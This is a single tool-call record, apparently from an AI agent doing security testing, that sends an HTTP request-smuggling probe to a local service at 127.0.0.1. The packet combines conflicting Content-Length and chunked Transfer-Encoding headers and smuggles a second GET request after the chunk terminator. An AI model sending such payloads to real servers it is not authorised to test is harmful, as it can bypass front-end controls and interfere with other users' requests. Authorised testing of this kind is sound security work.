# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"验证后端是否把 chunked 结束块后的内容解析为独立 HTTP 请求(走私可行性实证)","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\nGET /nonexistent_probe_zz HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":8},"identifier":"smuggle_probe_internal_request"}
```

